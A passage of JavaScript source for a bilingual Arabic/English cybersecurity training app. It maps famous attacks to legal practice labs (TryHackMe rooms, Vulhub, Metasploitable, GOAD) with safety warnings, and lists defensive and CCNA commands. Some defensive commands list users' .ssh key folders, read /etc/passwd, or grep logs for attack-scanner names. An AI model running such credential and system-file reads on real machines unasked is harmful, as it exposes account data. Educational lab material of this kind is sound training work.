    'Do not download an old Windows ISO from unknown sites; the room is the legal path',
    LM_NO_DIRECT[0] + ': TryHackMe Blue', LM_NO_DIRECT[1] + ': TryHackMe Blue',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'Room: افتح اللينك وشغّل الماشين من المتصفح',
    'Room: open the link and start the machine in your browser',
    'https://tryhackme.com/room/blue', 'room');
  labMap('🔵 BlueKeep — ثغرة RDP (2019)', 'room', 'متوسط',
    'Room جاهزة على TryHackMe اسمها BlueKeep، ويندوز قديم بـRDP ضعيف',
    'Ready-made TryHackMe room called BlueKeep, old Windows with vulnerable RDP',
    'المهاجم: AttackBox أو Kali بتاعتك، والهدف: ماشين الـRoom',
    'Attacker: AttackBox or your Kali; target: the room machine',
    LM_NET_ROOM[0], LM_NET_ROOM[1],
    'الـRoom دي ممكن تحتاج اشتراك Premium أو Max على TryHackMe',
    'This room may require a TryHackMe Premium or Max subscription',
    LM_NO_DIRECT[0] + ': TryHackMe BlueKeep', LM_NO_DIRECT[1] + ': TryHackMe BlueKeep',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'Room: افتح اللينك وشغّل الماشين من المتصفح',
    'Room: open the link and start the machine in your browser',
    'https://tryhackme.com/room/bluekeep', 'room');
  labMap('💔 Heartbleed (2014)', 'practical', 'متوسط',
    'Docker معزول بـOpenSSL ضعيف من Vulhub', 'Isolated Docker with vulnerable OpenSSL from Vulhub',
    'المهاجم: Kali، والهدف: كونتينر Vulhub openssl/CVE-2014-0160',
    'Attacker: Kali; target: the Vulhub openssl/CVE-2014-0160 container',
    LM_NET_LOCAL[0], LM_NET_LOCAL[1],
    'تسريب الذاكرة من الكونتينر بتاعك بس، ما تفحصش أي سيرفر حقيقي',
    'Memory leak from your container only; never probe a real server',
    'Vulhub الرسمي، فولدر openssl/CVE-2014-0160', 'Official Vulhub, folder openssl/CVE-2014-0160',
    LM_SIZE_DOCKER[0], LM_SIZE_DOCKER[1],
    'Docker: انسخ Vulhub وادخل الفولدر وشغّل docker compose up -d',
    'Docker: clone Vulhub, enter the folder, run docker compose up -d',
    LM_VULHUB, 'download');
  labMap('🎭 MITM — الرجل في المنتصف', 'practical', 'متوسط',
    'شبكة لاب داخلية بين ماشينزك انت بس', 'Internal lab network between your own machines only',
    'المهاجم: Kali، والهدف: Metasploitable 2 أو VM تانية بتاعتك، وضحية تجريبية من عندك',
    'Attacker: Kali; target: Metasploitable 2 or another VM of yours, with your own test victim',
    LM_NET_ISO[0], LM_NET_ISO[1],
    'أوعى تعمله على شبكة البيت أو أي شبكة فيها أجهزة ناس تانية',
    'Never do it on your home network or any network with other people devices',
    'Kali Linux VM جاهزة من kali.org الرسمي', 'Ready-made Kali Linux VM from the official kali.org',
    'حوالي 3–4 جيجا لصورة VM جاهزة', 'About 3-4 GB for a prebuilt VM image',
    'VM: نزل صورة VirtualBox أو VMware الجاهزة وغير كلمة المرور الافتراضية أول ما تشغلها',
    'VM: download the prebuilt VirtualBox or VMware image and change the default password on first boot',
    'https://www.kali.org/get-kali/#kali-virtual-machines', 'download');
  labMap('📡 LLMNR Poisoning بـResponder', 'practical', 'متقدم',
    'Active Directory Lab جاهز من GOAD، وابدأ بـMINILAB', 'Ready-made Active Directory lab from GOAD; start with MINILAB',
    'المهاجم: Kali عليها Responder، والهدف: Workstation ويندوز جوه الدومين، ومعاهم Domain Controller',
    'Attacker: Kali running Responder; target: a domain-joined Windows workstation, plus the Domain Controller',
    LM_NET_ISO[0], LM_NET_ISO[1],
    'Responder بيرد على طلبات أسماء، فلو اشتغل على شبكة حقيقية هيبوظ الدنيا ويعرضك لمشاكل',
    'Responder answers name requests, so on a real network it breaks things and gets you in trouble',
    'GOAD من GitHub الرسمي، لاب MINILAB', 'GOAD from the official GitHub, MINILAB lab',
    LM_SIZE_GOAD[0], LM_SIZE_GOAD[1], LM_RUN_GOAD[0], LM_RUN_GOAD[1],
    LM_GOAD, 'download');
  labMap('📶 Evil Twin وKRACK — هجمات الواي فاي', 'practical', 'متقدم',
    'الواي فاي بتاعك انت: راوترك وجهازك، مفيش ماشين تتنزل',
    'Your own Wi-Fi: your router and your device; there is no machine to download',
    'المهاجم: Kali بكارت واي فاي بيدعم Monitor Mode، والهدف: راوترك وموبايلك أو لابك انت',
    'Attacker: Kali with a Wi-Fi adapter that supports Monitor Mode; target: your router and your own phone or laptop',
    'شبكة الواي فاي بتاعتك بس، ويفضل راوتر لاب منفصل باسم شبكة تجريبي',
    'Your Wi-Fi network only, preferably a separate lab router with a test network name',
    'مفيش تنزيل ماشين، محتاج راوترك وجهازك وكارت Monitor Mode، وأوعى تقرب من شبكات الجيران',
    'No machine download; you need your router, your device and a Monitor Mode adapter, and never touch neighbours networks',
    'Aircrack-ng من الموقع الرسمي، وغالبًا موجود جاهز في Kali',
    'Aircrack-ng from the official site; usually already included in Kali',
    'صغير، وغالبًا مش هتحتاج تنزله أصلًا', 'Small, and you probably will not need to download it at all',
    'أداة: شغلها من Kali على كارت Monitor Mode ضد شبكتك انت بس',
    'Tool: run it from Kali with a Monitor Mode adapter against your own network only',
    'https://www.aircrack-ng.org/downloads.html', 'tool');
  labMap('🌊 SYN Flood — إغراق الخدمة', 'practical', 'مبتدئ',
    'Metasploitable 2 اللي عندك كهدف', 'Your Metasploitable 2 as the target',
    'المهاجم: Kali، والهدف: Metasploitable 2',
    'Attacker: Kali; target: Metasploitable 2',
    LM_NET_ISO[0], LM_NET_ISO[1],
    'مدة قصيرة جدًا وعلى ماشينك بس، الإغراق على أي خدمة حقيقية جريمة',
    'Very short duration and only on your machine; flooding a real service is a crime',
    'Metasploitable 2 من Rapid7 الرسمي', 'Metasploitable 2 from official Rapid7',
    LM_SIZE_META[0], LM_SIZE_META[1], LM_RUN_META[0], LM_RUN_META[1],
    LM_META, 'download');
  labMap('🔨 Brute Force — تخمين كلمات المرور', 'practical', 'مبتدئ',
    'Metasploitable 2 اللي عندك، خدمات SSH وFTP الضعيفة',
    'Your Metasploitable 2, weak SSH and FTP services',
    'المهاجم: Kali عليها Hydra، والهدف: Metasploitable 2 بحسابات تجريبية',
    'Attacker: Kali running Hydra; target: Metasploitable 2 with test accounts',
    LM_NET_ISO[0], LM_NET_ISO[1],
    'قوائم كلمات من عندك ولحسابات اللاب بس، ما تخمنش على أي حساب حقيقي',
    'Your own wordlists against lab accounts only; never guess against a real account',
    'Metasploitable 2 من Rapid7 الرسمي', 'Metasploitable 2 from official Rapid7',
    LM_SIZE_META[0], LM_SIZE_META[1], LM_RUN_META[0], LM_RUN_META[1],
    LM_META, 'download');
  labMap('🔓 كسر الهاشات بـJohn', 'practical', 'مبتدئ',
    'لاب محلي على جهازك أو Kali، بهاشات تجريبية انت عاملها',
    'Local lab on your machine or Kali, with test hashes you created',
    'المهاجم: Kali عليها John وhashcat، والهدف: ملف هاشات تجريبي من عندك',
    'Attacker: Kali running John and hashcat; target: a test hash file of yours',
    'محلي بالكامل من غير شبكة، وخد نسخة من ملفاتك قبل التجربة',
    'Fully local with no network; back up your files before experimenting',
    'هاشاتك التجريبية بس، ما تكسرش هاشات مسربة لناس حقيقية',
    'Your test hashes only; never crack leaked hashes of real people',
    'hashcat من الموقع الرسمي، وJohn غالبًا جاهز في Kali',
    'hashcat from the official site; John is usually ready in Kali',
    'صغير، عشرات الميجا وبيختلف حسب الإصدار', 'Small, tens of MB depending on version',
    'أداة: فك الضغط وشغلها من التيرمينال على ملف الهاش التجريبي',
    'Tool: unzip and run it from the terminal on your test hash file',
    'https://hashcat.net/hashcat/', 'tool');
  labMap('🎟️ Kerberoasting — سرقة تذاكر Kerberos', 'practical', 'متقدم',
    'Active Directory Lab جاهز من GOAD، وابدأ بـMINILAB', 'Ready-made Active Directory lab from GOAD; start with MINILAB',
    'المهاجم: Kali، والهدف: Domain Controller وحساب خدمة ضعيف جوه الدومين، ومعاهم Workstation',
    'Attacker: Kali; target: Domain Controller and a weak service account in the domain, plus a workstation',
    LM_NET_ISO[0], LM_NET_ISO[1],
    'تذاكر وحسابات اللاب بس، أي دومين حقيقي خط أحمر',
    'Lab tickets and accounts only; any real domain is a red line',
    'GOAD من GitHub الرسمي، لاب MINILAB', 'GOAD from the official GitHub, MINILAB lab',
    LM_SIZE_GOAD[0], LM_SIZE_GOAD[1], LM_RUN_GOAD[0], LM_RUN_GOAD[1],
    LM_GOAD, 'download');
  labMap('👻 Pass-the-Hash — الدخول بالهاش', 'practical', 'متقدم',
    'Active Directory Lab جاهز من GOAD، وابدأ بـMINILAB', 'Ready-made Active Directory lab from GOAD; start with MINILAB',
    'المهاجم: Kali، والهدف: Workstation ويندوز تانية جوه الدومين، ومعاهم Domain Controller',
    'Attacker: Kali; target: another domain-joined Windows workstation, plus the Domain Controller',
    LM_NET_ISO[0], LM_NET_ISO[1],
    'هاشات حسابات اللاب بس، ما تستخدمش هاش أي حساب حقيقي',
    'Lab account hashes only; never use a real account hash',
    'GOAD من GitHub الرسمي، لاب MINILAB', 'GOAD from the official GitHub, MINILAB lab',
    LM_SIZE_GOAD[0], LM_SIZE_GOAD[1], LM_RUN_GOAD[0], LM_RUN_GOAD[1],
    LM_GOAD, 'download');
  labMap('🧦 Credential Stuffing — إعادة استخدام المسرب', 'practical', 'مبتدئ',
    'OWASP Juice Shop محلي بحسابات تجريبية انت عاملها وكلمات مرور مكررة قصدًا',
    'Local OWASP Juice Shop with test accounts you created and intentionally reused passwords',
    'المهاجم: متصفحك أو سكربت صغير من عندك، والهدف: Juice Shop على جهازك',
    'Attacker: your browser or a small script of yours; target: Juice Shop on your machine',
    LM_NET_LOCAL[0], LM_NET_LOCAL[1],
    'أوعى تستخدم قوائم بيانات مسربة حقيقية ولا تجرب على أي موقع حقيقي',
    'Never use real leaked credential lists or try it on a real site',
    'OWASP Juice Shop من GitHub الرسمي', 'OWASP Juice Shop from the official GitHub',
    LM_SIZE_DOCKER[0], LM_SIZE_DOCKER[1],
    'Docker: docker run --rm -p 127.0.0.1:3000:3000 bkimminich/juice-shop',
    'Docker: docker run --rm -p 127.0.0.1:3000:3000 bkimminich/juice-shop',
    LM_JUICE, 'download');
  labMap('🐚 Shellshock (2014)', 'practical', 'متوسط',
    'Docker معزول بـBash ضعيف من Vulhub', 'Isolated Docker with vulnerable Bash from Vulhub',
    'المهاجم: Kali، والهدف: كونتينر Vulhub bash/CVE-2014-6271',
    'Attacker: Kali; target: the Vulhub bash/CVE-2014-6271 container',
    LM_NET_LOCAL[0], LM_NET_LOCAL[1],
    'الكونتينر ضعيف قصدًا، اقفله بعد ما تخلص وما تعرضوش بره جهازك',
    'The container is intentionally vulnerable; stop it afterwards and never expose it',
    'Vulhub الرسمي، فولدر bash/CVE-2014-6271', 'Official Vulhub, folder bash/CVE-2014-6271',
    LM_SIZE_DOCKER[0], LM_SIZE_DOCKER[1],
    'Docker: انسخ Vulhub وادخل الفولدر وشغّل docker compose up -d',
    'Docker: clone Vulhub, enter the folder, run docker compose up -d',
    LM_VULHUB, 'download');
  labMap('🐄 Dirty COW — رفع الصلاحيات (2016)', 'room', 'متوسط',
    'Room جاهزة على TryHackMe اسمها Linux PrivEsc، فيها مهمة Kernel Exploits وDirty COW',
    'Ready-made TryHackMe room called Linux PrivEsc, with a Kernel Exploits task covering Dirty COW',
    'المهاجم: AttackBox أو Kali بتاعتك، والهدف: VM لينكس الضعيفة في الـRoom',
    'Attacker: AttackBox or your Kali; target: the vulnerable Linux VM in the room',
    LM_NET_ROOM[0], LM_NET_ROOM[1],
    'استغلال الكيرنل ممكن يوقع النظام، عشان كده مكانه الـRoom المعزولة مش جهازك الأساسي',
    'Kernel exploitation can crash the system, so it belongs in the isolated room, not your main machine',
    LM_NO_DIRECT[0] + ': TryHackMe Linux PrivEsc', LM_NO_DIRECT[1] + ': TryHackMe Linux PrivEsc',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'Room: افتح اللينك وشغّل الماشين وروح لمهمة Kernel Exploits',
    'Room: open the link, start the machine, go to the Kernel Exploits task',
    'https://tryhackme.com/room/linuxprivesc', 'room');
  labMap('🖨️ PrintNightmare — ثغرة الطباعة (2021)', 'room', 'متوسط',
    'Room جاهزة على TryHackMe اسمها PrintNightmare، ويندوز ضعيف جاهز هناك',
    'Ready-made TryHackMe room called PrintNightmare, with vulnerable Windows ready there',
    'المهاجم: AttackBox أو Kali بتاعتك، والهدف: ماشين الويندوز في الـRoom',
    'Attacker: AttackBox or your Kali; target: the Windows machine in the room',
    LM_NET_ROOM[0], LM_NET_ROOM[1],
    'نسخة ويندوز الحالية المحدثة مش هتوريك الثغرة، والـRoom ممكن تحتاج اشتراك Premium أو Max',
    'A current patched Windows will not show the flaw, and the room may require Premium or Max',
    LM_NO_DIRECT[0] + ': TryHackMe PrintNightmare', LM_NO_DIRECT[1] + ': TryHackMe PrintNightmare',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'Room: افتح اللينك وشغّل الماشين من المتصفح',
    'Room: open the link and start the machine in your browser',
    'https://tryhackme.com/room/printnightmarehpzqlp8', 'room');
  labMap('🕸️ Reverse Shell — الشل العكسي', 'practical', 'مبتدئ',
    'Metasploitable 2 اللي عندك كهدف', 'Your Metasploitable 2 as the target',
    'المهاجم: Kali عليها Listener، والهدف: Metasploitable 2',
    'Attacker: Kali running a listener; target: Metasploitable 2',
    LM_NET_ISO[0], LM_NET_ISO[1],
    'الشل يرجع من ماشين اللاب لجهازك بس، ما تبعتش Payload لأي حد',
    'The shell connects back from your lab machine to you only; never send a payload to anyone',
    'Metasploitable 2 من Rapid7 الرسمي', 'Metasploitable 2 from official Rapid7',
    LM_SIZE_META[0], LM_SIZE_META[1], LM_RUN_META[0], LM_RUN_META[1],
    LM_META, 'download');
  labMap('🪱 Morris Worm — أول دودة (1988)', 'simulation', 'مبتدئ',
    'محاكاة ودراسة تاريخية بس من تقرير GAO الرسمي', 'Historical simulation and study only, from the official GAO report',
    'مفيش ماشينز، قراءة وتحليل لطريقة الانتشار والدفاع',
    'No machines; reading and analysis of propagation and defense',
    LM_NET_SIM[0], LM_NET_SIM[1],
    'ما تكتبش ولا تشغلش أي دودة، حتى لو على سبيل التجربة بره بيئة معزولة تمامًا',
    'Never write or run any worm, even as an experiment outside a fully isolated environment',
    LM_SIM_ONLY[0] + ': تقرير GAO عن حادثة 1988', LM_SIM_ONLY[1] + ': GAO report on the 1988 incident',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'دراسة: افتح التقرير واقرأ ملخص الحادثة والدروس',
    'Study: open the report and read the incident summary and lessons',
    'https://www.gao.gov/products/imtec-89-57?order=name&sort=desc', 'report');
  labMap('🐛 vsftpd Backdoor — الباب الخلفي (2011)', 'practical', 'مبتدئ',
    'Metasploitable 2 اللي عندك، خدمة vsftpd الضعيفة', 'Your Metasploitable 2, vulnerable vsftpd service',
    'المهاجم: Kali عليها Metasploit، والهدف: Metasploitable 2',
    'Attacker: Kali running Metasploit; target: Metasploitable 2',
    LM_NET_ISO[0], LM_NET_ISO[1],
    'الماشين دي ضعيفة قصدًا، ما توصلهاش بالإنترنت أبدًا',
    'This machine is intentionally vulnerable; never connect it to the internet',
    'Metasploitable 2 من Rapid7 الرسمي', 'Metasploitable 2 from official Rapid7',
    LM_SIZE_META[0], LM_SIZE_META[1], LM_RUN_META[0], LM_RUN_META[1],
    LM_META, 'download');
  labMap('🏭 Stuxnet (2010)', 'simulation', 'متقدم',
    'محاكاة ودراسة وكشف بس من تنبيه CISA الرسمي', 'Simulation, study and detection only, from the official CISA advisory',
    'مفيش ماشينز ولا أنظمة تحكم، تحليل للتقنية والدفاع بس',
    'No machines and no control systems; technique and defense analysis only',
    LM_NET_SIM[0], LM_NET_SIM[1],
    'مالوير حقيقي يستهدف بنية تحتية، ما يتنفذش ولا يتنزل بأي شكل',
    'Real malware targeting infrastructure; never execute or download it in any form',
    LM_SIM_ONLY[0] + ': تنبيه CISA عن Stuxnet', LM_SIM_ONLY[1] + ': CISA advisory on Stuxnet',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'دراسة: افتح تنبيه CISA واقرأ طرق الانتشار والتخفيف',
    'Study: open the CISA advisory and read propagation and mitigation',
    'https://www.cisa.gov/ics/advisories/ICSA-10-238-01B', 'report');
  labMap('🦠 NotPetya — التدمير المتنكر (2017)', 'simulation', 'متقدم',
    'محاكاة ودراسة وكشف بس من تنبيه CISA الرسمي', 'Simulation, study and detection only, from the official CISA alert',
    'مفيش ماشينز، تحليل لطريقة الانتشار والدفاع بس',
    'No machines; propagation and defense analysis only',
    LM_NET_SIM[0], LM_NET_SIM[1],
    'ده مدمر مش فدية حقيقية، ما يتنفذش ولا يتنزل بأي شكل',
    'This is a wiper, not real ransomware; never execute or download it in any form',
    LM_SIM_ONLY[0] + ': تنبيه CISA عن NotPetya', LM_SIM_ONLY[1] + ': CISA alert on NotPetya',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'دراسة: افتح تنبيه CISA واقرأ طرق الانتشار والوقاية',
    'Study: open the CISA alert and read propagation and prevention',
    'https://www.cisa.gov/news-events/alerts/2017/07/01/petya-ransomware', 'report');
  labMap('☀️ SolarWinds (2020)', 'simulation', 'متقدم',
    'محاكاة ودراسة سلسلة إمداد وكشف بس من تنبيه CISA الرسمي',
    'Supply-chain simulation, study and detection only, from the official CISA advisory',
    'مفيش ماشينز، تحليل لاختراق التحديثات والدفاع بس',
    'No machines; update-compromise and defense analysis only',
    LM_NET_SIM[0], LM_NET_SIM[1],
    'ما تزرعش باب خلفي في أي برنامج حقيقي، الدراسة هنا للفهم والكشف بس',
    'Never plant a backdoor in real software; this study is for understanding and detection only',
    LM_SIM_ONLY[0] + ': تنبيه CISA AA20-352A', LM_SIM_ONLY[1] + ': CISA advisory AA20-352A',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'دراسة: افتح تنبيه CISA واقرأ سلسلة الهجوم والمؤشرات',
    'Study: open the CISA advisory and read the attack chain and indicators',
    'https://www.cisa.gov/news-events/cybersecurity-advisories/aa20-352a', 'report');
  labMap('⛽ Colonial Pipeline (2021)', 'simulation', 'متوسط',
    'محاكاة ودراسة فدية وكشف بس من تنبيه CISA وFBI الرسمي',
    'Ransomware simulation, study and detection only, from the official CISA and FBI advisory',
    'مفيش ماشينز، تحليل للدخول الأول والدفاع بس',
    'No machines; initial-access and defense analysis only',
    LM_NET_SIM[0], LM_NET_SIM[1],
    'ما تنفذش فدية ولا تقرب من أي بنية تحتية، الدراسة للوقاية بس',
    'Never run ransomware or approach any infrastructure; study is for prevention only',
    LM_SIM_ONLY[0] + ': تنبيه CISA وFBI عن DarkSide', LM_SIM_ONLY[1] + ': CISA and FBI advisory on DarkSide',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'دراسة: افتح التنبيه واقرأ التخفيف والعزل بين IT وOT',
    'Study: open the advisory and read mitigation and IT/OT segmentation',
    'https://www.cisa.gov/news-events/cybersecurity-advisories/aa21-131a', 'report');
  labMap('🧩 XZ Utils Backdoor (2024)', 'simulation', 'متقدم',
    'محاكاة ودراسة وكشف بس من صفحة مشروع XZ الرسمية، وفحص إصدار xz على جهازك آمن',
    'Simulation, study and detection only, from the official XZ project page; checking your xz version is safe',
    'مفيش ماشينز، تحليل لسلسلة الإمداد وفحص إصدار بس',
    'No machines; supply-chain analysis and version checking only',
    LM_NET_SIM[0], LM_NET_SIM[1],
    'ما تنزلش النسخ الملوثة ولا تزرع باب خلفي، افحص إصدارك وحدث بس',
    'Never download the poisoned releases or plant a backdoor; check your version and update only',
    LM_SIM_ONLY[0] + ': صفحة XZ Utils الرسمية عن الباب الخلفي',
    LM_SIM_ONLY[1] + ': official XZ Utils page on the backdoor',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'دراسة: افتح الصفحة الرسمية واقرأ الحقائق والإصدارات المصابة',
    'Study: open the official page and read the facts and affected versions',
    'https://www.tukaani.org/xz-backdoor/', 'report');
  labMap('🎣 التصيد والهندسة الاجتماعية', 'simulation', 'مبتدئ',
    'محاكاة توعية وكشف بس من إرشادات CISA الرسمية', 'Awareness simulation and detection only, from official CISA guidance',
    'مفيش ماشينز ولا صفحات تصيد، تدريب على ملاحظة العلامات والإبلاغ',
    'No machines and no phishing pages; training to spot signs and report',
    LM_NET_SIM[0], LM_NET_SIM[1],
    'ما تعملش صفحة تصيد حقيقية ولا تبعت رسائل خداع لأي حد',
    'Never build a real phishing page or send deceptive messages to anyone',
    LM_SIM_ONLY[0] + ': إرشادات CISA لتجنب التصيد', LM_SIM_ONLY[1] + ': CISA guidance to avoid phishing',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'دراسة: افتح إرشادات CISA واتدرب على العلامات الحمرا',
    'Study: open the CISA guidance and practice the red flags',
    'https://www.cisa.gov/secure-our-world/teach-employees-avoid-phishing', 'report');
  labMap('📱 SIM Swap — سرقة رقم الموبايل', 'simulation', 'مبتدئ',
    'محاكاة ودراسة وحماية بس من دليل FCC الرسمي', 'Simulation, study and protection only, from the official FCC guide',
    'مفيش ماشينز ولا أرقام حقيقية، فهم للخدعة وطرق الحماية',
    'No machines and no real numbers; understanding the scam and protection',
    LM_NET_SIM[0], LM_NET_SIM[1],
    'ما تتواصلش مع شركة اتصالات بانتحال حد ولا تحاول تنقل رقم مش بتاعك',
    'Never impersonate anyone to a carrier or try to move a number that is not yours',
    LM_SIM_ONLY[0] + ': دليل FCC عن احتيال الموبايل وSIM Swap',
    LM_SIM_ONLY[1] + ': FCC guide on cell phone fraud and SIM swap',
    LM_SIZE_NONE[0], LM_SIZE_NONE[1],
    'دراسة: افتح دليل FCC واقرأ الحماية وقفل الحساب',
    'Study: open the FCC guide and read protection and account locks',
    'https://www.fcc.gov/cell-phone-fraud', 'report');

  function famousLabMapOf(attackTitle) {
    return FAMOUS_LAB_MAP[attackTitle] || null;
  }
  function famousLabSearchText(attackTitle) {
    var m = FAMOUS_LAB_MAP[attackTitle];
    if (!m) return '';
    return [m.type, m.difficulty, m.lab, m.labEn, m.machines, m.machinesEn,
      m.network, m.networkEn, m.safety, m.safetyEn, m.download.name,
      m.download.nameEn, m.download.size, m.download.sizeEn,
      m.download.run, m.download.runEn, m.download.url, m.download.kind,
      '🧪 هتنفذها على إيه؟ What will you run it on? lab map خريطة اللاب',
      m.type === 'practical' ? '✅ تنفيذ عملي في لابك hands-on practical' :
        m.type === 'room' ? '🎓 Room أو منصة مصرح بيها authorized room platform' :
        '🛑 محاكاة ودراسة بس simulation study only'
    ].join(' ');
  }

  /* Defense */
  extraSteps(DEFENSE_PLAYBOOKS, [
    ['📘 عقلية المدافع', 'نسخة من إعدادات SSH قبل أي تعديل', 'cp -a /etc/ssh/sshd_config ~/sshd_config.bak', 'ترجع لها لو تعديلك قفل عليك الدخول', 'Back up SSH config before editing', 'Restore it if your edit locks you out'],
    ['👀 علامات الاختراق', 'محاولات دخول فاشلة بالأسماء', 'sudo lastb -n 20', 'يوزرز غريبة بتتجرب على جهازك', 'Failed logins with usernames', 'Strange usernames being tried on your machine'],
    ['👀 علامات الاختراق', 'مفاتيح SSH المزروعة', 'ls -la /home/*/.ssh/ 2>/dev/null', 'مفتاح ما حطيتوش انت يعني باب خلفي', 'Planted SSH keys', 'A key you did not add means a backdoor'],
    ['🔌 البورتات والاتصالات', 'مين فاتح أي اتصال', 'sudo lsof -i -P -n | head -30', 'كل عملية واتصالها الشبكي باسمها', 'Who owns each connection', 'Every process with its network connection by name'],
    ['🌐 كشف هجمات الويب', 'أخطاء سيرفر الويب', 'sudo tail -n 50 /var/log/apache2/error.log', 'محاولات فاشلة وأخطاء بتكشف الهجوم', 'Web server errors', 'Failed attempts and errors that reveal the attack'],
    ['🌐 كشف هجمات الويب', 'بصمات أدوات الفحص في اللوجز', 'sudo grep -iE "sqlmap|nikto|nmap" /var/log/apache2/access.log | head', 'أدوات هجوم سايبة اسمها في الطلبات', 'Scanner fingerprints in logs', 'Attack tools leaving their names in requests'],
    ['🔨 كشف التخمين وإيقافه', 'حالة fail2ban العامة', 'sudo fail2ban-client status', 'السجون الشغالة وعدد المحظورين في كل واحد', 'Overall fail2ban status', 'Active jails and banned counts in each'],
    ['🧱 الجدار الناري', 'قواعد UFW مرقمة', 'sudo ufw status numbered', 'الترقيم بيخلي حذف قاعدة معينة سهل', 'Numbered UFW rules', 'Numbering makes deleting one rule easy'],
    ['🧱 الجدار الناري', 'اقفل Telnet خالص', 'sudo ufw deny 23/tcp', 'بروتوكول من غير تشفير ما يستاهلش يفضل مفتوح', 'Block Telnet completely', 'An unencrypted protocol does not deserve to stay open'],
    ['🩹 التحديثات والثغرات', 'حزم مستنية تحديث', 'apt list --upgradable', 'اعرف اللي ناقص قبل ما المهاجم يعرفه', 'Packages waiting for updates', 'Know what is missing before an attacker does'],
    ['🦠 لو شكيت في اختراق', 'احفظ اللوجز قبل أي حاجة', 'sudo tar -czf ~/incident-logs.tar.gz /var/log/auth.log /var/log/syslog', 'الأدلة الأول، وبعدين التنضيف', 'Preserve logs before anything', 'Evidence first, cleanup after'],
    ['💾 النسخ الاحتياطي ضد الفدية', 'اختبر نسختك الاحتياطية', 'tar -tzf backup.tar.gz | head', 'نسخة ما اتجربتش مش نسخة احتياطية', 'Test your backup', 'An untested backup is not a backup'],
    ['💾 النسخ الاحتياطي ضد الفدية', 'بصمة النسخة الاحتياطية', 'sha256sum backup.tar.gz', 'تتأكد بعدين إن الملف ما اتلعبش فيه', 'Backup fingerprint', 'Later you can confirm the file was not tampered with'],
    ['🎣 كشف التصيد', 'سجلات حماية دومين المرسل', 'dig TXT example.com', 'غياب SPF وDMARC علامة دومين سهل الانتحال', 'Sender domain protection records', 'Missing SPF and DMARC means an easy-to-spoof domain'],
    ['📡 مراقبة الشبكة', 'مراقبة دخول SSH وRDP', "sudo tcpdump -i any -nn 'port 22 or port 3389' -c 20", 'مين بيحاول يدخل على خدمات الإدارة', 'Watch SSH and RDP traffic', 'Who is trying to reach management services'],
    ['📡 مراقبة الشبكة', 'افحص شهادة TLS لموقعك', 'echo | openssl s_client -connect {IP}:443 -servername {IP} 2>/dev/null | openssl x509 -noout -dates -subject', 'تاريخ انتهاء الشهادة وصاحبها قبل ما تنتهي وتوقع الموقع', 'Check your site TLS certificate', 'Expiry date and owner before it expires and breaks the site'],
    ['🏋️ تدريب عملي للمدافع', 'خط أساس للمستخدمين', 'cut -d: -f1 /etc/passwd > ~/baseline-users.txt', 'قارن بيه بعدين عشان تلقط أي حساب جديد', 'Baseline of users', 'Compare later to catch any new account']
  ]);

  /* CCNA */
  extraSteps(CCNA_PLAYBOOKS, [
    ['📘 نموذج OSI وTCP/IP', 'إصدار نظام الجهاز', 'show version', 'الموديل والنظام ووقت التشغيل من أول أمر', 'Device software version', 'Model, OS and uptime from the first command'],
    ['🔢 عناوين IP وSubnetting', 'الشبكات المتصلة مباشرة', 'show ip route connected', 'الشبكات اللي الجهاز شايفها من غير راوتنج', 'Directly connected networks', 'Networks the device sees without routing'],
    ['🔀 السويتشينج وVLAN', 'قائمة VLANs', 'show vlan brief', 'كل VLAN وبورتاتها في جدول واحد', 'VLAN list', 'Every VLAN and its ports in one table'],
    ['🔀 السويتشينج وVLAN', 'حالة الترنك', 'show interfaces trunk', 'الترنكات وVLANs اللي معدية عليها', 'Trunk status', 'Trunks and the VLANs crossing them'],
    ['🔀 السويتشينج وVLAN', 'حالة Spanning Tree', 'show spanning-tree', 'مين الجذر وأي بورتات مقفولة لمنع الحلقات', 'Spanning Tree status', 'Who is root and which ports block loops'],
    ['🛣️ الراوتنج', 'جيران OSPF', 'show ip ospf neighbor', 'علاقة الجيرة قامت ولا واقفة في النص', 'OSPF neighbors', 'Whether adjacency formed or stuck halfway'],
    ['🛣️ الراوتنج', 'بروتوكولات الراوتنج الشغالة', 'show ip protocols', 'إيه اللي شغال وإعداداته الأساسية', 'Running routing protocols', 'What is running and its basic settings'],
    ['🌍 NAT وDHCP وDNS', 'ترجمات NAT الحالية', 'show ip nat translations', 'مين اتترجم لمين دلوقت على الراوتر', 'Current NAT translations', 'Who is translated to whom right now'],
    ['🌍 NAT وDHCP وDNS', 'عناوين DHCP المتوزعة', 'show ip dhcp binding', 'كل جهاز وخد عنوان إيه من الخادم', 'DHCP leases handed out', 'Each device and the address it received'],
    ['🧱 ACL وقوائم التحكم', 'كل قوائم التحكم', 'show access-lists', 'القوائم وقواعدها وعدادات المطابقة', 'All access lists', 'Lists, their rules and match counters'],
    ['⌨️ أوامر سيسكو IOS', 'دخول وضع الإعدادات', 'configure terminal', 'من هنا تبدأ تعدل إعدادات الجهاز', 'Enter configuration mode', 'From here you edit device settings'],
    ['⌨️ أوامر سيسكو IOS', 'حفظ الإعدادات بسرعة', 'write memory', 'اختصار حفظ الإعدادات الجارية في الذاكرة', 'Save settings quickly', 'Shortcut to save running config to memory'],
    ['⌨️ أوامر سيسكو IOS', 'إلغاء حد الأسطر', 'terminal length 0', 'المخرجات الطويلة تطلع مرة واحدة من غير More', 'Disable line paging', 'Long output prints at once without More prompts'],
    ['📶 الوايرلس', 'حالة واي فاي اللاب', 'netsh wlan show interfaces', 'الشبكة المتصلة وقوة الإشارة من ويندوز', 'Laptop Wi-Fi status', 'Connected network and signal from Windows'],
    ['🩺 تشخيص الأعطال', 'حالة كل البورتات', 'show interfaces status', 'متصل ولا مقفول وسرعته في جدول واحد', 'All port statuses', 'Connected or down and speed in one table'],
    ['🩺 تشخيص الأعطال', 'الأجهزة الجارة', 'show cdp neighbors', 'مين متوصل بيك مباشرة وبأي بورت', 'Neighbor devices', 'Who connects directly to you and on which port'],
